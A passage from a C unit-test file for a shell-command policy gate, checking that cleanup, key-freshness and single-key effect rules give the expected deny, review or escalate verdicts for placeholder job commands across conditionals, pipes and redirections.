  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check(gate, "reserve_job A && release_job A", SG_EFFECT_NO_MATCH, 0, 0);
  sg_effect_result_t got =
      check(gate, "reserve_job A", SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 953);
  const shell_dep_cmd_t *owner = &graph.nodes[got.first_owner].cmd;
  CHECK(owner->token_lens[0] == sizeof("reserve_job") - 1 &&
        !memcmp(owner->tokens[0], "reserve_job", sizeof("reserve_job") - 1));
  CHECK(sg_result_deciding_policy(&result).effect_rule_id == 953);
  check(gate, "reserve_job A && release_job B", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 953);
  check(gate, "reserve_job A && release_job ./A", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 953);
  check(gate, "reserve_job A && release_job a", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 953);
  check(gate, "reserve_job 'Job A' && release_job Job\\ A", SG_EFFECT_NO_MATCH,
        0, 0);
  check(gate, "! reserve_job A || release_job A", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "! reserve_job A && release_job A", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 953);
  check(gate, "reserve_job A || release_job A", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 953);
  check(gate, "reserve_job A && ! release_job A", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "reserve_job A && { release_job A || probe; }",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "reserve_job A && { release_job A && exit 0; }",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "release_job A; reserve_job A", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 953);
  check(gate, "reserve_job A && release_job A; reserve_job A",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 953);
  check(gate, "reserve_job A; reserve_job A; release_job A", SG_EFFECT_NO_MATCH,
        0, 0);
  check(gate,
        "reserve_job A && { if probe; then release_job A; "
        "else release_job A; fi; }",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate,
        "reserve_job A && { if probe; then release_job A; "
        "else release_job B; fi; }",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 953);
  check(gate,
        "reserve_job A && { if probe; then exit 0; "
        "else release_job A; fi; }",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 953);
  check(gate,
        "reserve_job A && { if probe; then release_job A; exit 1; "
        "else release_job A; fi; }",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "reserve_job A && release_job A <config", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 953);
  check(gate, "reserve_job A && { release_job A <config || release_job A; }",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "reserve_job A <config && release_job A", SG_EFFECT_NO_MATCH, 0,
        0);
  check(gate, "reserve_job A && release_job \"$id\"", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 953);
  check(gate, "reserve_job \"$id\" && release_job A", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 953);
  check(gate, "release_job \"$id\"", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "exit 0; reserve_job \"$id\"", SG_EFFECT_NO_MATCH, 0, 0);
  sg_effect_clause_t original = rule.first;
  st_policy_t *fail = command_policy("false *");
  const sg_effect_operand_model_t never = {
      .shape_policy = fail,
      .command = OPERAND_TEXT("false"),
      .argument = 1,
  };
  rule.first.owner_policy = fail;
  rule.first.operand_model = &never;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check(gate, "false A", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "false \"$id\"", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "! false A || release_job A", SG_EFFECT_NO_MATCH, 0, 0);
  rule.first = original;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  st_policy_free(fail);
  check(gate, "reserve_job A; reserve_job B; release_job B; release_job A",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "reserve_job A; reserve_job B; release_job B", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 953);
  check(gate,
        "if probe; then reserve_job A && release_job A; "
        "else reserve_job B && release_job B; fi",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate,
        "if probe; then reserve_job A && release_job B; "
        "else reserve_job B && release_job A; fi",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 953);
  check(gate,
        "reserve_job A; reserve_job B; "
        "release_job A <config; release_job B",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 953);
  CHECK(sg_result_deciding_policy(&result).effect_rule_id == 953);
  check(gate,
        "reserve_job A; reserve_job B; "
        "{ release_job A <config || release_job A; }; release_job B",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate,
        "reserve_job A; reserve_job B; if probe; then "
        "release_job A; release_job B; exit 1; "
        "else release_job B; release_job A; fi",
        SG_EFFECT_NO_MATCH, 0, 0);
  got = check(gate,
              "reserve_job A; reserve_job B; if probe; then "
              "release_job A; release_job B; exit 1; else release_job B; fi",
              SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 953);
  CHECK(sg_result_deciding_policy(&result).effect_rule_id == 953);
  CHECK(graph.nodes[got.first_owner].cmd.tokens[1][0] == 'A');
  sg_effect_result_t missing =
      check(gate, "reserve_job B; reserve_job A; release_job B",
            SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 953);
  CHECK(graph.nodes[missing.first_owner].cmd.tokens[1][0] == 'A');
  CHECK(sg_result_deciding_policy(&result).effect_rule_id == 953);
  check(gate,
        "reserve_job A; reserve_job B; release_job A; release_job \"$id\"",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 953);
  check(gate, "reserve_job A; reserve_job B; release_job C", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 953);
  check(gate,
        "if probe; then reserve_job A; release_job B; "
        "else reserve_job B; release_job A; fi",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 953);
  check(gate,
        "if probe; then reserve_job A; release_job A; exit 1; "
        "else reserve_job B; release_job B; fi",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "reserve_job A; release_job A; false && reserve_job B",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "reserve_job A; reserve_job B; ! release_job A; ! release_job B",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate,
        "reserve_job A; reserve_job B; release_job A; "
        "release_job B <config || release_job B",
        SG_EFFECT_NO_MATCH, 0, 0);
  const char *cold_source =
      "reserve_job B; release_job B; reserve_job A; exit 0";
  sg_effect_result_t cold_got =
      check(gate, cold_source, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 953);
  CHECK(graph.nodes[cold_got.first_owner].cmd.tokens[0] ==
        strstr(cold_source, "reserve_job A"));
  CHECK(sg_result_deciding_policy(&result).effect_rule_id == 953);
  check(gate, "reserve_job A && exit 1", SG_EFFECT_UNKNOWN, SG_VERDICT_DENY,
        953);
  check(gate, "false && reserve_job A; exit 1", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "reserve_job A; reserve_job B; release_job A; release_job C",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 953);
  check(gate, "! reserve_job A || exit 0", SG_EFFECT_UNKNOWN, SG_VERDICT_DENY,
        953);
  check(gate,
        "true <config && reserve_job A || { reserve_job B; release_job B; }",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 953);
  check(gate,
        "reserve_job A; reserve_job B; "
        "release_job A <config || release_job A; release_job B",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate,
        "reserve_job A; reserve_job B; "
        "if probe; then release_job A; release_job B; "
        "else release_job B; release_job A; fi",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate,
        "reserve_job A; reserve_job B; "
        "if probe; then release_job A; else release_job B; fi",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 953);
  clean.argument = 0;
  clean.from_end = true;
  clean.operand_prefix = (sg_effect_operand_bytes_t)OPERAND_TEXT("id=");
  clean.unresolved_prefix = (sg_effect_operand_bytes_t)OPERAND_TEXT("id=?");
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check(gate, "reserve_job A && release_job --done id=A", SG_EFFECT_NO_MATCH, 0,
        0);
  check(gate, "reserve_job A && release_job --done id=B", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 953);
  check(gate, "reserve_job A && release_job --done 'id=?'", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 953);
  clean.argument = 1;
  clean.from_end = false;
  clean.operand_prefix = clean.unresolved_prefix =
      (sg_effect_operand_bytes_t){0};
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check(gate, "reserve_job A | release_job A", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 953);
  check(gate, "release_job A | probe", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "reserve_job A | probe", SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 953);
  sg_effect_rule_t bad = rule;
  bad.join = SG_EFFECT_JOIN_FILE;
  CHECK(sg_gate_set_effect_rules(gate, &bad, 1) == SG_ERR_INVALID);
  bad = rule;
  bad.second.kind = SG_EFFECT_COMMAND_FILE_OPERAND;
  CHECK(sg_gate_set_effect_rules(gate, &bad, 1) == SG_ERR_INVALID);
  bad = rule;
  bad.invalidator = &rule.first;
  CHECK(sg_gate_set_effect_rules(gate, &bad, 1) == SG_ERR_INVALID);
  bad = rule;
  bad.second.owner_policy = NULL;
  CHECK(sg_gate_set_effect_rules(gate, &bad, 1) == SG_ERR_INVALID);
  check(gate, "reserve_job A; release_job B", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 953);
  sg_effect_rule_t rules[3] = {rule, rule, rule};
  sg_effect_operand_model_t other = clean;
  other.argument = 2;
  rules[0].id = 954;
  rules[0].outcome = SG_VERDICT_REVIEW;
  rules[1].id = 955;
  rules[1].outcome = SG_VERDICT_REVIEW;
  rules[2].id = 956;
  rules[2].second.operand_model = &other;
  CHECK(sg_gate_set_effect_rules(gate, rules, 3) == SG_OK);
  check(gate, "reserve_job A; release_job A B", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 956);
  check(gate, "reserve_job A; release_job B A", SG_EFFECT_UNKNOWN,
        SG_VERDICT_REVIEW, 954);
  check(gate, "reserve_job A; release_job A A", SG_EFFECT_NO_MATCH, 0, 0);
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  char prefix[] = "id=";
  clean.operand_prefix =
      (sg_effect_operand_bytes_t){prefix, sizeof(prefix) - 1};
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  prefix[0] = 'x';
  clean.argument = 2;
  check(gate, "reserve_job A; release_job id=A", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "reserve_job A; release_job id=B", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 953);
  clean.argument = 1;
  clean.operand_prefix = (sg_effect_operand_bytes_t){0};
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  /* Independent two-arm oracle: a reached arm covers A only if it
   * attempts A's release, regardless of which modeled exit it reaches. */
  static const char *arms[] = {"release_job A", "release_job B", "exit 1"};
  static const char *conds[] = {"true", "false", "probe"};
  for (unsigned c = 0; c < 3; ++c) {
    for (unsigned l = 0; l < 3; ++l) {
      for (unsigned r = 0; r < 3; ++r) {
        char source[256];
        int n = snprintf(source, sizeof source,
                         "reserve_job A && { if %s; then %s; else %s; fi; }",
                         conds[c], arms[l], arms[r]);
        CHECK(n > 0 && (size_t)n < sizeof source);
        bool unclear = (c != 1 && l != 0) || (c != 0 && r != 0);
        check(gate, source, unclear ? SG_EFFECT_UNKNOWN : SG_EFFECT_NO_MATCH,
              unclear ? SG_VERDICT_DENY : 0, unclear ? 953 : 0);
      }
    }
  }
  sg_gate_free(gate);
  st_policy_free(cleaner);
  st_policy_free(creator);
  st_policy_free(commands);
}

static void test_cleanup_after_single_reverse_query(void) {
  sg_gate_t *gate = sg_gate_new();
  CHECK(gate && sg_gate_set_cwd(gate, "/project") == SG_OK);
  CHECK(sg_gate_set_suggestions(gate, false) == SG_OK);
  st_policy_t *reserve = command_policy("reserve_job *");
  st_policy_t *release = command_policy("release_job *");
  const sg_effect_operand_model_t make = {.command =
                                              OPERAND_TEXT("reserve_job"),
                                          .argument = 1,
                                          .shape_policy = reserve};
  const sg_effect_operand_model_t clear = {.command =
                                               OPERAND_TEXT("release_job"),
                                           .argument = 1,
                                           .shape_policy = release};
  sg_effect_rule_t rules[] = {
      {.id = 8100,
       .outcome = SG_VERDICT_DENY,
       .action = SG_EFFECT_REQUIRE_CLEANUP_ATTEMPT,
       .join = SG_EFFECT_JOIN_FILE,
       .first = {.kind = SG_EFFECT_COMMAND_FILE_OPERAND,
                 .owner_policy = reserve,
                 .operand_model = &make,
                 .path = "/project/P",
                 .path_length = 10},
       .second = {.kind = SG_EFFECT_COMMAND_FILE_OPERAND,
                  .owner_policy = release,
                  .operand_model = &clear,
                  .path = "/project/P",
                  .path_length = 10}},
      {.id = 8101,
       .outcome = SG_VERDICT_DENY,
       .action = SG_EFFECT_REQUIRE_CLEANUP_ATTEMPT,
       .first = {.kind = SG_EFFECT_COMMAND_KEY,
                 .owner_policy = reserve,
                 .operand_model = &make},
       .second = {.kind = SG_EFFECT_COMMAND_KEY,
                  .owner_policy = release,
                  .operand_model = &clear}},
  };
  CHECK(sg_gate_set_effect_rules(gate, rules, 2) == SG_OK);
  check(gate, "reserve_job P; release_job P; reserve_job A; release_job A",
        SG_EFFECT_NO_MATCH, 0, 0);
  sg_effect_result_t missing =
      check(gate, "reserve_job P; release_job P; reserve_job A",
            SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 8101);
  CHECK(graph.nodes[missing.first_owner].cmd.tokens[1][0] == 'A');
  CHECK(sg_result_deciding_policy(&result).effect_rule_id == 8101);
  check(gate,
        "reserve_job P; release_job P; reserve_job A; "
        "if probe; then release_job A; else release_job A; fi",
        SG_EFFECT_NO_MATCH, 0, 0);
  sg_gate_free(gate);
  st_policy_free(release);
  st_policy_free(reserve);
}

static void test_declared_fresh_key(void) {
  sg_gate_t *gate = sg_gate_new();
  CHECK(gate && sg_gate_set_cwd(gate, "/project") == SG_OK);
  CHECK(sg_gate_set_suggestions(gate, false) == SG_OK);
  st_policy_t *commands = command_policy("send_job *");
  add_command_pattern(commands, "send_job * *");
  add_command_pattern(commands, "build_job *");
  add_command_pattern(commands, "build_job * *");
  add_command_pattern(commands, "revise_job *");
  add_command_pattern(commands, "probe");
  add_command_pattern(commands, "true");
  add_command_pattern(commands, "true A");
  add_command_pattern(commands, "false");
  add_command_pattern(commands, "exit 0");
  st_policy_t *sender = command_policy("send_job *");
  add_command_pattern(sender, "send_job * *");
  st_policy_t *builder = command_policy("build_job *");
  add_command_pattern(builder, "build_job * *");
  st_policy_t *reviser = command_policy("revise_job *");
  CHECK(sg_gate_add_policy_borrowed(gate, commands, SG_VERDICT_ALLOW) == SG_OK);
  sg_effect_operand_model_t consume = {
      .shape_policy = sender,
      .command = OPERAND_TEXT("send_job"),
      .argument = 1,
  };
  sg_effect_operand_model_t produce = {
      .shape_policy = builder,
      .command = OPERAND_TEXT("build_job"),
      .argument = 1,
  };
  sg_effect_operand_model_t revise = {
      .shape_policy = reviser,
      .command = OPERAND_TEXT("revise_job"),
      .argument = 1,
  };
  sg_effect_clause_t invalidator = {
      .kind = SG_EFFECT_COMMAND_KEY,
      .owner_policy = reviser,
      .operand_model = &revise,
  };
  sg_effect_rule_t rule = {
      .id = 957,
      .outcome = SG_VERDICT_DENY,
      .action = SG_EFFECT_REQUIRE_FRESH_KEY,
      .invalidator = &invalidator,
      .first = {.kind = SG_EFFECT_COMMAND_KEY,
                .owner_policy = sender,
                .operand_model = &consume},
      .second = {.kind = SG_EFFECT_COMMAND_KEY,
                 .owner_policy = builder,
                 .operand_model = &produce},
  };
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check(gate, "build_job A && send_job A", SG_EFFECT_NO_MATCH, 0, 0);
  sg_effect_result_t got =
      check(gate, "send_job A", SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 957);
  const shell_dep_cmd_t *owner = &graph.nodes[got.first_owner].cmd;
  CHECK(owner->token_lens[0] == sizeof("send_job") - 1 &&
        !memcmp(owner->tokens[0], "send_job", sizeof("send_job") - 1));
  CHECK(sg_result_deciding_policy(&result).effect_rule_id == 957);
  check(gate, "build_job A && { build_job A || send_job A; }",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 957);
  check(gate, "build_job A && { build_job A && send_job A; }",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "build_job A; send_job A", SG_EFFECT_UNKNOWN, SG_VERDICT_DENY,
        957);
  check(gate, "build_job A && { build_job B; send_job A; }", SG_EFFECT_NO_MATCH,
        0, 0);
  check(gate, "build_job A && send_job ./A", SG_EFFECT_UNKNOWN, SG_VERDICT_DENY,
        957);
  check(gate, "build_job A && send_job a", SG_EFFECT_UNKNOWN, SG_VERDICT_DENY,
        957);
  check(gate, "build_job 'Job A' && send_job Job\\ A", SG_EFFECT_NO_MATCH, 0,
        0);
  check(gate, "! build_job A || send_job A", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "! build_job A && send_job A", SG_EFFECT_UNKNOWN, SG_VERDICT_DENY,
        957);
  check(gate, "build_job A && { ! build_job A && send_job A; }",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 957);
  check(gate, "if probe; then build_job A; else build_job A; fi && send_job A",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "if probe; then build_job A; else build_job B; fi && send_job A",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 957);
  check(gate,
        "build_job A && { if probe; then build_job A; else true; fi; send_job "
        "A; }",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 957);
  check(gate, "build_job A && build_job B && { build_job A; send_job B; }",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(
      gate,
      "build_job A && build_job B && { build_job A; send_job B; send_job A; }",
      SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 957);
  check(gate,
        "if probe; then build_job A && send_job A; "
        "else build_job B && send_job B; fi",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "build_job A && { build_job \"$id\"; send_job A; }",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 957);
  check(gate, "build_job \"$id\" && send_job A", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 957);
  check(gate, "build_job A && send_job \"$id\"", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 957);
  check(gate, "build_job \"$id\"; build_job A && send_job A",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "build_job A && { revise_job A; send_job A; }", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 957);
  check(gate, "build_job A && { revise_job A; build_job A && send_job A; }",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "build_job A && { revise_job B; send_job A; }",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "build_job A && { revise_job A || send_job A; }",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 957);
  check(gate,
        "build_job A && { if probe; then revise_job A; else revise_job B; fi; "
        "send_job A; }",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 957);
  check(gate,
        "build_job A && { if probe; then revise_job A; else revise_job B; fi; "
        "build_job A && send_job A; }",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "build_job A && { revise_job \"$id\"; send_job A; }",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 957);
  check(
      gate,
      "build_job A && build_job B && { revise_job B; send_job A; send_job B; }",
      SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 957);
  CHECK(sg_result_deciding_policy(&result).effect_rule_id == 957);
  check(gate,
        "build_job A && build_job B && { revise_job B; "
        "build_job B && { send_job A; send_job B; }; }",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate,
        "build_job A && build_job B && { if probe; then "
        "revise_job A; send_job B; else revise_job B; send_job A; fi; }",
        SG_EFFECT_NO_MATCH, 0, 0);
  got = check(gate,
              "build_job A && build_job B && { if probe; then "
              "revise_job A; send_job A; else revise_job B; send_job A; fi; }",
              SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 957);
  CHECK(sg_result_deciding_policy(&result).effect_rule_id == 957);
  CHECK(graph.nodes[got.first_owner].cmd.tokens[1][0] == 'A');
  sg_effect_clause_t original = rule.second;
  st_policy_t *fixed = command_policy("true A");
  const sg_effect_operand_model_t always = {
      .shape_policy = fixed,
      .command = OPERAND_TEXT("true"),
      .argument = 1,
  };
  rule.second.owner_policy = fixed;
  rule.second.operand_model = &always;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check(gate, "true A && { true A <config || send_job A; }", SG_EFFECT_NO_MATCH,
        0, 0);
  check(gate, "true A <config || send_job A", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 957);
  rule.second = original;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  st_policy_free(fixed);
  rule.invalidator = &rule.first;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check(gate, "build_job A && send_job A", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "build_job A && { send_job A; send_job A; }", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 957);
  rule.invalidator = &rule.second;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check(gate, "build_job A && { build_job A && send_job A; }",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "build_job A && { build_job A || send_job A; }",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 957);
  rule.invalidator = &invalidator;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check(gate, "build_job A && { probe >A; send_job A; }", SG_EFFECT_NO_MATCH, 0,
        0);
  check(gate, "build_job A && { false && revise_job A; send_job A; }",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "build_job A && { exit 0; send_job A; }", SG_EFFECT_NO_MATCH, 0,
        0);
  check(gate, "build_job A | send_job A", SG_EFFECT_UNKNOWN, SG_VERDICT_DENY,
        957);
  check(gate, "build_job A | probe", SG_EFFECT_NO_MATCH, 0, 0);
  produce.argument = 0;
  produce.from_end = true;
  produce.operand_prefix = (sg_effect_operand_bytes_t)OPERAND_TEXT("build=");
  consume.argument = 2;
  consume.operand_prefix = (sg_effect_operand_bytes_t)OPERAND_TEXT("item=");
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check(gate, "build_job staged build=A && send_job out item=A",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "build_job staged build=A && send_job out item=B",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 957);
  produce.argument = consume.argument = 1;
  produce.from_end = false;
  produce.operand_prefix = consume.operand_prefix =
      (sg_effect_operand_bytes_t){0};
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  sg_effect_rule_t bad = rule;
  bad.join = SG_EFFECT_JOIN_FILE;
  CHECK(sg_gate_set_effect_rules(gate, &bad, 1) == SG_ERR_INVALID);
  bad = rule;
  bad.first.kind = SG_EFFECT_COMMAND_FILE_OPERAND;
  CHECK(sg_gate_set_effect_rules(gate, &bad, 1) == SG_ERR_INVALID);
  bad = rule;
  bad.second.owner_policy = NULL;
  CHECK(sg_gate_set_effect_rules(gate, &bad, 1) == SG_ERR_INVALID);
  bad = rule;
  sg_effect_clause_t file_invalid = invalidator;
  file_invalid.kind = SG_EFFECT_COMMAND_FILE_OPERAND;
  bad.invalidator = &file_invalid;
  CHECK(sg_gate_set_effect_rules(gate, &bad, 1) == SG_ERR_INVALID);
  check(gate, "build_job A && { build_job A || send_job A; }",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 957);
  sg_effect_rule_t rules[3] = {rule, rule, rule};
  rules[0].id = 958;
  rules[1].id = 959;
  rules[2].id = 960;
  rules[0].action = rules[1].action = SG_EFFECT_REQUIRE_PRIOR_SUCCESS;
  CHECK(sg_gate_set_effect_rules(gate, rules, 3) == SG_OK);
  check(gate, "build_job A && { build_job A || send_job A; }",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 960);
  CHECK(sg_result_deciding_policy(&result).effect_rule_id == 960);
  check(gate, "build_job A && build_job A && send_job A", SG_EFFECT_NO_MATCH, 0,
        0);
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  rules[0] = rules[1] = rules[2] = rule;
  rules[0].id = 961;
  rules[1].id = 962;
  rules[2].id = 963;
  rules[0].outcome = SG_VERDICT_REVIEW;
  rules[1].outcome = SG_VERDICT_NEEDS_REASON;
  rules[2].outcome = SG_VERDICT_DENY_ESCALATE;
  CHECK(sg_gate_set_effect_rules(gate, rules, 3) == SG_OK);
  check(gate, "build_job A && { revise_job A; send_job A; }", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY_ESCALATE, 963);
  CHECK(sg_result_deciding_policy(&result).effect_rule_id == 963);
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  /* Independent static oracle: only revision of A loses freshness;
   * if a repair fails, that arm exits before the observation. */
  static const char *arms[] = {
      "true",
      "revise_job A",
      "revise_job B",
      "build_job A || exit 0",
  };
  static const char *conds[] = {"true", "false", "probe"};
  for (unsigned c = 0; c < 3; ++c) {
    for (unsigned l = 0; l < 4; ++l) {
      for (unsigned r = 0; r < 4; ++r) {
        char source[256];
        int n = snprintf(
            source, sizeof source,
            "build_job A && { if %s; then %s; else %s; fi; send_job A; }",
            conds[c], arms[l], arms[r]);
        CHECK(n > 0 && (size_t)n < sizeof source);
        bool unclear = (c != 1 && l == 1) || (c != 0 && r == 1);
        check(gate, source, unclear ? SG_EFFECT_UNKNOWN : SG_EFFECT_NO_MATCH,
              unclear ? SG_VERDICT_DENY : 0, unclear ? 957 : 0);
      }
    }
  }
  /* Dropping the optional role does not drop the producer reset. */
  rule.invalidator = NULL;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check(gate, "build_job A && { revise_job A; send_job A; }",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "build_job A && { build_job A || send_job A; }",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 957);
  sg_gate_free(gate);
  st_policy_free(reviser);
  st_policy_free(builder);
  st_policy_free(sender);
  st_policy_free(commands);
}

static void test_declared_key_budget(void) {
  sg_gate_t *gate = sg_gate_new();
  CHECK(gate && sg_gate_set_cwd(gate, "/project") == SG_OK);
  CHECK(sg_gate_set_suggestions(gate, false) == SG_OK);
  st_policy_t *commands = command_policy("expire_job *");
  add_command_pattern(commands, "expire_job * *");
  add_command_pattern(commands, "probe");
  add_command_pattern(commands, "true");
  add_command_pattern(commands, "true A");
  add_command_pattern(commands, "false");
  add_command_pattern(commands, "exit 0");
  st_policy_t *selector = command_policy("expire_job *");
  add_command_pattern(selector, "expire_job * *");
  CHECK(sg_gate_add_policy_borrowed(gate, commands, SG_VERDICT_ALLOW) == SG_OK);
  sg_effect_operand_model_t model = {
      .shape_policy = selector,
      .command = OPERAND_TEXT("expire_job"),
      .argument = 1,
  };
  sg_effect_rule_t rule = {
      .id = 964,
      .outcome = SG_VERDICT_DENY,
      .action = SG_EFFECT_REQUIRE_SINGLE_KEY,
      .first = {.kind = SG_EFFECT_COMMAND_KEY,
                .owner_policy = selector,
                .operand_model = &model},
  };
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check(gate, "expire_job A; expire_job A", SG_EFFECT_NO_MATCH, 0, 0);
  sg_effect_result_t got = check(gate, "expire_job A; expire_job B",
                                 SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 964);
  const shell_dep_cmd_t *owner = &graph.nodes[got.first_owner].cmd;
  CHECK(owner->token_lens[1] == 1 && owner->tokens[1][0] == 'B');
  CHECK(sg_result_deciding_policy(&result).effect_rule_id == 964);
  check(gate, "expire_job 'Job A'; expire_job Job\\ A", SG_EFFECT_NO_MATCH, 0,
        0);
  check(gate, "expire_job A; expire_job ./A", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 964);
  check(gate, "expire_job A; expire_job a", SG_EFFECT_UNKNOWN, SG_VERDICT_DENY,
        964);
  check(gate, "if probe; then expire_job A; else expire_job B; fi",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate,
        "if probe; then expire_job A; else expire_job B; fi; expire_job B",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 964);
  check(gate, "if probe; then expire_job B; else true; fi; expire_job B",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "expire_job A || expire_job B", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 964);
  check(gate, "! expire_job A && expire_job B", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 964);
  check(gate, "false && expire_job A; expire_job B", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "expire_job A; exit 0; expire_job B", SG_EFFECT_NO_MATCH, 0, 0);
  st_policy_t *setup = command_policy("true A");
  const sg_effect_operand_model_t fixed = {
      .shape_policy = setup,
      .command = OPERAND_TEXT("true"),
      .argument = 1,
  };
  sg_effect_clause_t original = rule.first;
  rule.first.owner_policy = setup;
